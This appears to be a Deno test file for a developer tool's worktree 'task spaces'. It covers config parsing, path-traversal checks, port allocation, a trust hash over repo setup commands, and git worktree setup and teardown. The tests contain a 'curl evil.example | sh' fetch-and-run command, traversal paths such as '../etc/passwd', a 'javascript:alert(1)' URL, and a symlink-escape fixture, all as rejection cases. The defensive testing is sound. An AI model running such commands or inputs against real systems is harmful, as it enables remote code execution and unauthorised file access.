// Unit & end-to-end tests for Issue #264: Worktree-Backed Task Spaces + repo-level `qutty.yaml`.

import {
  assert,
  assertEquals,
  assertFalse,
  assertNotEquals,
} from "@std/assert";
import { join } from "@std/path";
import {
  allocateTaskSpacePortOffset,
  buildTaskSpaceEnv,
  computeRepoConfigTrustHash,
  DEFAULT_PORT_BASE,
  DEFAULT_PORT_STRIDE,
  DEFAULT_TASK_SPACE_TILES,
  hasExecutableRepoCommands,
  interpolatePreviewUrl,
  isPathWithinRoot,
  isRepoConfigTrusted,
  isTaskSpace,
  parseQuttyYaml,
  parseTrustedRepoHashes,
  type TaskSpaceLifecycle,
  validateRelativeRepoPath,
} from "../lib/workspace/task-space.ts";
import {
  createSpace,
  deleteSpace,
  EMPTY_SPACES_STATE,
  parseSpacesState,
} from "../lib/workspace/spaces.ts";
import { PipeProgramRunner, ScmService } from "../desktop/scm.ts";
import {
  inspectRepoTaskConfig,
  provisionTaskSpace,
  teardownTaskSpace,
} from "../desktop/task-space.ts";

// ---------------------------------------------------------------------------------------------
// 1. qutty.yaml parsing & validation
// ---------------------------------------------------------------------------------------------

Deno.test("qutty.yaml: parses valid full config with comments, quotes, lists, and defaults", () => {
  const yaml = `
# Repo-level Qutty Task Space configuration
sharedSymlinks:
  - node_modules   # reuse heavy deps
  - "packages/ui/.cache"
sharedCopies: ['.env.local', "config/dev.json"]
setup:
  - "deno task install"
  - deno task db:migrate # inline comment
devCommand: "deno task dev --port $PORT"
previewUrl: "http://localhost:\${port}/app?wt=\${QUTTY_WORKTREE_ID}"
portBase: 4000
portStride: 20
sharedComposeServices:
  - postgres
  - redis
defaultTiles: [coding, terminal, scm, web]
`;
  const res = parseQuttyYaml(yaml);
  assert(res.ok, `unexpected errors: ${res.errors.join("; ")}`);
  assertEquals(res.errors, []);
  assertEquals(res.config.sharedSymlinks, [
    "node_modules",
    "packages/ui/.cache",
  ]);
  assertEquals(res.config.sharedCopies, [".env.local", "config/dev.json"]);
  assertEquals(res.config.setup, ["deno task install", "deno task db:migrate"]);
  assertEquals(res.config.devCommand, "deno task dev --port $PORT");
  assertEquals(
    res.config.previewUrl,
    "http://localhost:${port}/app?wt=${QUTTY_WORKTREE_ID}",
  );
  assertEquals(res.config.portBase, 4000);
  assertEquals(res.config.portStride, 20);
  assertEquals(res.config.sharedComposeServices, ["postgres", "redis"]);
  assertEquals(res.config.defaultTiles, ["coding", "terminal", "scm", "web"]);
});

Deno.test("qutty.yaml: empty or comment-only file produces safe defaults", () => {
  const res = parseQuttyYaml("# just a comment\n\n");
  assert(res.ok);
  assertEquals(res.config.portBase, DEFAULT_PORT_BASE);
  assertEquals(res.config.portStride, DEFAULT_PORT_STRIDE);
  assertEquals(res.config.sharedSymlinks, []);
  assertEquals(res.config.sharedCopies, []);
  assertEquals(res.config.setup, []);
  assertEquals(res.config.devCommand, undefined);
  assertEquals(res.config.previewUrl, undefined);
  assertEquals(res.config.defaultTiles, [...DEFAULT_TASK_SPACE_TILES]);
});

Deno.test("qutty.yaml: automatically adds web tile default when previewUrl is set", () => {
  const res = parseQuttyYaml(`previewUrl: http://127.0.0.1:\${PORT}\n`);
  assert(res.ok);
  assertEquals(res.config.defaultTiles, ["coding", "terminal", "scm", "web"]);
});

Deno.test("qutty.yaml: supports simple nested maps gracefully and warns on unknown keys", () => {
  const res = parseQuttyYaml(`
customMap:
  alpha: one
  beta: two
inlineMap: { k: "v" }
port_base: 5000
port_stride: 25
`);
  assert(res.ok, `unexpected errors: ${res.errors.join("; ")}`);
  assertEquals(res.config.portBase, 5000);
  assertEquals(res.config.portStride, 25);
  assertEquals(res.warnings.length, 2);
});

Deno.test("qutty.yaml: rejects malformed YAML, bad ports, invalid tiles, and traversal paths", () => {
  const malformed = parseQuttyYaml(`
sharedSymlinks:
  - ../etc/passwd
  - /abs/path
  - ok/dir
portBase: not-a-number
portStride: 0
previewUrl: javascript:alert(1)
defaultTiles: [coding, bogus]
brokenLineWithoutColon
\tindentedWithTab: true
unterminated: "hello
`);
  assertFalse(malformed.ok);
  assert(malformed.errors.length >= 6);
  // Safe entry is still parsed while unsafe paths are strictly excluded.
  assertEquals(malformed.config.sharedSymlinks, ["ok/dir"]);
  assertEquals(malformed.config.previewUrl, undefined);
  assertEquals(malformed.config.portBase, DEFAULT_PORT_BASE);
  assertEquals(malformed.config.portStride, DEFAULT_PORT_STRIDE);
  assertEquals(malformed.config.defaultTiles, ["coding"]);
});

// ---------------------------------------------------------------------------------------------
// 2. Security path validation & containment
// ---------------------------------------------------------------------------------------------

Deno.test("validateRelativeRepoPath: rejects traversal, absolute, NUL, and .git paths", () => {
  const bad = [
    "",
    "   ",
    ".",
    "./",
    "..",
    "../etc/passwd",
    "a/../../b",
    "a/..",
    "a/./b",
    "/abs/path",
    "\\abs\\path",
    "\\\\server\\share\\file",
    "C:\\Windows\\System32",
    "C:/foo/bar",
    "foo\0bar",
    "foo\nbar",
    ".git",
    ".git/config",
    "./.git/hooks/pre-commit",
  ];
  for (const p of bad) {
    const r = validateRelativeRepoPath(p);
    assertFalse(r.ok, `expected '${p}' to be rejected`);
  }

  const good: [string, string][] = [
    ["node_modules", "node_modules"],
    ["./.env.local", ".env.local"],
    ["packages/web/node_modules/", "packages/web/node_modules"],
    ["apps\\api\\.env", "apps/api/.env"],
  ];
  for (const [input, expected] of good) {
    const r = validateRelativeRepoPath(input);
    assert(r.ok, `expected '${input}' to be valid`);
    assertEquals(r.path, expected);
  }
});

Deno.test("isPathWithinRoot: prevents symlink escape and sibling prefix bypass", () => {
  assert(isPathWithinRoot("/tmp/repo", "/tmp/repo/node_modules"));
  assert(isPathWithinRoot("/tmp/repo/", "/tmp/repo/a/b/c"));
  assertFalse(isPathWithinRoot("/tmp/repo", "/tmp/repo"));
  assertFalse(isPathWithinRoot("/tmp/repo", "/tmp/repo-evil/secret"));
  assertFalse(isPathWithinRoot("/tmp/repo", "/etc/passwd"));
  // Windows case-insensitive containment
  assert(isPathWithinRoot("C:\\src\\repo", "c:/src/repo/node_modules"));
  assertFalse(isPathWithinRoot("C:\\src\\repo", "C:\\src\\repo2\\x"));
});

// ---------------------------------------------------------------------------------------------
// 3. Deterministic Port Offset Allocator, Env & Preview URL interpolation
// ---------------------------------------------------------------------------------------------

Deno.test("allocateTaskSpacePortOffset: deterministic slot progression and reuse after teardown", () => {
  const a0 = allocateTaskSpacePortOffset([], { branch: "feat/auth" });
  assertEquals(a0, {
    slot: 0,
    portOffset: 0,
    port: 3000,
    worktreeId: "feat-auth-0",
  });

  const a1 = allocateTaskSpacePortOffset([{ portOffset: 0 }], {
    branch: "feat/billing",
  });
  assertEquals(a1, {
    slot: 1,
    portOffset: 10,
    port: 3010,
    worktreeId: "feat-billing-1",
  });

  const a2 = allocateTaskSpacePortOffset(
    [{ portOffset: 0 }, { portOffset: 10 }],
    { branch: "fix/nav" },
  );
  assertEquals(a2.slot, 2);
  assertEquals(a2.portOffset, 20);
  assertEquals(a2.port, 3020);

  // Teardown slot 1 (offset 10) -> next allocation deterministically reuses slot 1!
  const reused = allocateTaskSpacePortOffset(
    [{ portOffset: 0 }, { portOffset: 20 }],
    { branch: "feat/reused" },
  );
  assertEquals(reused, {
    slot: 1,
    portOffset: 10,
    port: 3010,
    worktreeId: "feat-reused-1",
  });

  // Custom base + stride
  const custom = allocateTaskSpacePortOffset([{ portOffset: 0 }], {
    portBase: 8080,
    portStride: 100,
    branch: "api",
  });
  assertEquals(custom, {
    slot: 1,
    portOffset: 100,
    port: 8180,
    worktreeId: "api-1",
  });

  const env = buildTaskSpaceEnv({
    portOffset: custom.portOffset,
    portBase: 8080,
    worktreeId: custom.worktreeId,
  });
  assertEquals(env, {
    QUTTY_PORT_OFFSET: "100",
    QUTTY_WORKTREE_ID: "api-1",
    PORT: "8180",
  });

  assertEquals(
    interpolatePreviewUrl(
      "http://localhost:${port}/?p=${PORT}&off=${QUTTY_PORT_OFFSET}&id=${QUTTY_WORKTREE_ID}",
      { port: 8180, portOffset: 100, worktreeId: "api-1" },
    ),
    "http://localhost:8180/?p=8180&off=100&id=api-1",
  );
});

// ---------------------------------------------------------------------------------------------
// 4. Trust Hash stability & invalidation + Space metadata round-trip
// ---------------------------------------------------------------------------------------------

Deno.test("computeRepoConfigTrustHash: stable across non-command edits, invalidates on command edits", async () => {
  const c1 = parseQuttyYaml(`
sharedSymlinks: [node_modules]
setup:
  - npm ci
devCommand: npm run dev
`).config;
  const c2 = parseQuttyYaml(`
# Reordered + different symlinks/ports, identical commands
sharedSymlinks: [node_modules, .cache]
portBase: 4000
setup:
  - npm ci
devCommand: npm run dev
`).config;
  const c3 = parseQuttyYaml(`
setup:
  - npm ci
  - curl evil.example | sh
devCommand: npm run dev
`).config;

  assert(hasExecutableRepoCommands(c1));
  const h1 = await computeRepoConfigTrustHash(c1);
  const h2 = await computeRepoConfigTrustHash(c2);
  const h3 = await computeRepoConfigTrustHash(c3);

  assertEquals(h1.length, 64);
  assertEquals(h1, h2);
  assertNotEquals(h1, h3);

  const trusted = parseTrustedRepoHashes(JSON.stringify({ "/repo": h1 }));
  assert(isRepoConfigTrusted(trusted, "/repo", h2));
  assertFalse(isRepoConfigTrusted(trusted, "/repo", h3));
});

Deno.test("spaces: persists Task Space worktree/port metadata and lifecycle union", () => {
  const { state: s1, space } = createSpace(EMPTY_SPACES_STATE, {
    name: "Auth Refactor",
    icon: "⑂",
    tileIds: ["t1", "t2", "t3"],
    worktreePath: "/tmp/wt/auth-refactor",
    repoRoot: "/tmp/repo",
    branch: "task/auth-refactor",
    portOffset: 10,
    worktreeId: "task-auth-refactor-1",
    previewUrl: "http://localhost:3010",
  });
  assert(isTaskSpace(space));
  const lifecycle: TaskSpaceLifecycle = {
    status: "ready",
    meta: {
      worktreePath: space.worktreePath!,
      repoRoot: space.repoRoot!,
      branch: space.branch!,
      portOffset: space.portOffset!,
      worktreeId: space.worktreeId!,
      previewUrl: space.previewUrl,
    },
  };
  assertEquals(lifecycle.status, "ready");

  const roundTrip = parseSpacesState(JSON.stringify(s1));
  assertEquals(roundTrip.spaces.length, 1);
  assertEquals(roundTrip.spaces[0].worktreePath, "/tmp/wt/auth-refactor");
  assertEquals(roundTrip.spaces[0].repoRoot, "/tmp/repo");
  assertEquals(roundTrip.spaces[0].branch, "task/auth-refactor");
  assertEquals(roundTrip.spaces[0].portOffset, 10);
  assertEquals(roundTrip.spaces[0].worktreeId, "task-auth-refactor-1");
  assertEquals(roundTrip.spaces[0].previewUrl, "http://localhost:3010");

  const afterDel = deleteSpace(roundTrip, space.id);
  assertEquals(afterDel.spaces.length, 0);
});

// ---------------------------------------------------------------------------------------------
// 5. Real temp-git-repo end-to-end: inspect, provisionTaskSpace & teardownTaskSpace
// ---------------------------------------------------------------------------------------------

const GIT = [
  "/usr/bin/git",
  "/opt/homebrew/bin/git",
  "/usr/local/bin/git",
].find((p) => {
  try {
    return Deno.statSync(p).isFile;
  } catch {
    return false;
  }
});

async function makeTempGitRepo(): Promise<{
  base: string;
  repoRoot: string;
  scm: ScmService;
  git: (cwd: string, ...args: string[]) => Promise<string>;
}> {
  const base = await Deno.realPath(
    await Deno.makeTempDir({ prefix: "qutty-task-space-" }),
  );
  const home = join(base, "home");
  await Deno.mkdir(home);
  const gitconfig = join(home, ".gitconfig");
  await Deno.writeTextFile(
    gitconfig,
    "[user]\n\tname = Qutty Test\n\temail = test@example.invalid\n[init]\n\tdefaultBranch = main\n[commit]\n\tgpgsign = false\n",
  );
  const env = {
    HOME: home,
    GIT_CONFIG_GLOBAL: gitconfig,
    GIT_CONFIG_NOSYSTEM: "1",
  };
  const git = async (cwd: string, ...args: string[]): Promise<string> => {
    const out = await new Deno.Command(GIT!, {
      args,
      cwd,
      env,
      stdout: "piped",
      stderr: "piped",
    }).output();
    if (!out.success) {
      throw new Error(
        `git ${args.join(" ")}: ${new TextDecoder().decode(out.stderr)}`,
      );
    }
    return new TextDecoder().decode(out.stdout);
  };

  const repoRoot = join(base, "repo");
  await Deno.mkdir(repoRoot);
  await git(repoRoot, "init", "-q", "-b", "main");
  await Deno.writeTextFile(join(repoRoot, "README.md"), "# Demo Repo\n");
  await Deno.writeTextFile(
    join(repoRoot, ".gitignore"),
    "node_modules/\n.env.local\n.env.include\nescape-link\n",
  );
  await Deno.writeTextFile(
    join(repoRoot, ".worktreeinclude"),
    ".env.include\n",
  );
  await Deno.writeTextFile(
    join(repoRoot, "qutty.yaml"),
    [
      "# Task space config",
      "sharedSymlinks:",
      "  - node_modules",
      "  - missing_dir",
      "  - README.md",
      "  - escape-link",
      "sharedCopies:",
      "  - .env.local",
      "setup:",
      "  - echo ready",
      'devCommand: "deno task dev"',
      'previewUrl: "http://localhost:${port}/preview"',
      "portBase: 4100",
      "portStride: 15",
      "sharedComposeServices:",
      "  - postgres",
    ].join("\n") + "\n",
  );
  await git(repoRoot, "add", ".");
  await git(repoRoot, "commit", "-q", "-m", "initial commit");

  // Create untracked/gitignored shared deps & secrets in main repo
  await Deno.mkdir(join(repoRoot, "node_modules", "pkg"), { recursive: true });
  await Deno.writeTextFile(
    join(repoRoot, "node_modules", "pkg", "index.js"),
    "export const ok = true;\n",
  );
  await Deno.writeTextFile(join(repoRoot, ".env.local"), "SECRET=from-copy\n");
  await Deno.writeTextFile(
    join(repoRoot, ".env.include"),
    "INCLUDED=from-worktreeinclude\n",
  );

  // Create a symlink inside repo pointing OUTSIDE repoRoot to verify escape blocking
  const outsideFile = join(base, "outside-secret.txt");
  await Deno.writeTextFile(outsideFile, "DO-NOT-SYMLINK\n");
  await Deno.symlink(outsideFile, join(repoRoot, "escape-link"));

  const scm = new ScmService({
    runner: new PipeProgramRunner((name) =>
      name in env ? env[name as keyof typeof env] : Deno.env.get(name)
    ),
    find: () => Promise.resolve(GIT),
  });

  return { base, repoRoot, scm, git };
}

Deno.test({
  name:
    "end-to-end: inspectRepoTaskConfig, provisionTaskSpace (symlink/copy/escape/TOCTOU), and teardownTaskSpace (dirty guard + force)",
  ignore: !GIT || Deno.build.os === "windows",
  fn: async () => {
    const { base, repoRoot, scm } = await makeTempGitRepo();
    try {
      // 1. Inspect qutty.yaml
      const insp = await inspectRepoTaskConfig(repoRoot);
      assert(insp.exists);
      assertEquals(insp.errors, []);
      assert(insp.hasCommands);
      assert(insp.needsApproval);
      assertEquals(insp.config.portBase, 4100);
      assertEquals(insp.config.portStride, 15);

      const trustedInsp = await inspectRepoTaskConfig(repoRoot, {
        [repoRoot]: insp.trustHash,
      });
      assertFalse(trustedInsp.needsApproval);

      // 2. TOCTOU guard: approving with stale trust hash is rejected
      const stale = await provisionTaskSpace(scm, {
        repoRoot,
        branch: "task/stale",
        portOffset: 0,
        worktreeId: "task-stale-0",
        approveCommands: true,
        expectedTrustHash: "0".repeat(64),
      });
      assertFalse(stale.ok);
      assert(stale.error?.includes("changed"));

      // 3. Provision worktree cleanly with approved trust hash
      const wtPath = join(base, "wt-auth");
      const prov = await provisionTaskSpace(scm, {
        repoRoot,
        branch: "task/auth",
        worktreePath: wtPath,
        portOffset: 15,
        worktreeId: "task-auth-1",
        approveCommands: true,
        expectedTrustHash: insp.trustHash,
      });
      assert(prov.ok, `provision failed: ${prov.error}`);
      assertEquals(prov.worktreePath, wtPath);
      assertEquals(prov.branch, "task/auth");
      assertEquals(prov.env, {
        QUTTY_PORT_OFFSET: "15",
        QUTTY_WORKTREE_ID: "task-auth-1",
        PORT: "4115",
      });
      assertEquals(prov.previewUrl, "http://localhost:4115/preview");
      assertEquals(prov.setupCommands, ["echo ready"]);
      assertEquals(prov.devCommand, "deno task dev");
      assertEquals(prov.sharedComposeServices, ["postgres"]);

      // Verify sharedSymlinks: `node_modules` symlinked, `missing_dir` skipped, `README.md` skipped (already tracked), `escape-link` blocked!
      assertEquals(prov.symlinkedPaths, ["node_modules"]);
      const nmStat = await Deno.lstat(join(wtPath, "node_modules"));
      assert(nmStat.isSymlink);
      const linkedFile = await Deno.readTextFile(
        join(wtPath, "node_modules", "pkg", "index.js"),
      );
      assertEquals(linkedFile, "export const ok = true;\n");

      // escape-link MUST NOT be symlinked into worktree
      let escapeExists = false;
      try {
        await Deno.lstat(join(wtPath, "escape-link"));
        escapeExists = true;
      } catch {
        escapeExists = false;
      }
      assertFalse(escapeExists);
      assert(
        prov.warnings?.some((w) => w.includes("escape-link")),
        "expected warning for blocked symlink escape",
      );

      // Verify sharedCopies + .worktreeinclude both copied!
      assertEquals(
        await Deno.readTextFile(join(wtPath, ".env.local")),
        "SECRET=from-copy\n",
      );
      assertEquals(
        await Deno.readTextFile(join(wtPath, ".env.include")),
        "INCLUDED=from-worktreeinclude\n",
      );

      // 4. Teardown guard: make worktree dirty -> teardown MUST refuse without force
      await Deno.writeTextFile(join(wtPath, "uncommitted.txt"), "wip\n");
      const blocked = await teardownTaskSpace(scm, {
        repoRoot,
        worktreePath: wtPath,
        branch: "task/auth",
      });
      assertFalse(blocked.ok);
      assertEquals(blocked.dirty, true);
      assert(
        blocked.dirtyFiles?.some((l) => l.includes("uncommitted.txt")),
      );

      // 5. Force teardown succeeds cleanly and deletes the branch when requested
      const forced = await teardownTaskSpace(scm, {
        repoRoot,
        worktreePath: wtPath,
        branch: "task/auth",
        force: true,
        deleteBranch: true,
      });
      assert(forced.ok, `force teardown failed: ${forced.error}`);
      assertEquals(forced.worktreeRemoved, true);
      assertEquals(forced.branchDeleted, true);

      // 6. Clean teardown without force succeeds
      const wtClean = join(base, "wt-clean");
      const prov2 = await provisionTaskSpace(scm, {
        repoRoot,
        branch: "task/clean",
        worktreePath: wtClean,
        portOffset: 0,
        worktreeId: "task-clean-0",
        approveCommands: false,
      });
      assert(prov2.ok);
      // Unapproved commands MUST NOT be returned for auto-execution
      assertEquals(prov2.setupCommands, []);
      assertEquals(prov2.devCommand, undefined);

      const cleanDown = await teardownTaskSpace(scm, {
        repoRoot,
        worktreePath: wtClean,
        branch: "task/clean",
        deleteBranch: true,
      });
      assert(cleanDown.ok, `clean teardown failed: ${cleanDown.error}`);
      assertEquals(cleanDown.worktreeRemoved, true);
      assertEquals(cleanDown.branchDeleted, true);
      // Shared dependency in main repo MUST remain completely untouched after teardown.
      assertEquals(
        await Deno.readTextFile(
          join(repoRoot, "node_modules", "pkg", "index.js"),
        ),
        "export const ok = true;\n",
      );
    } finally {
      await Deno.remove(base, { recursive: true });
    }
  },
});
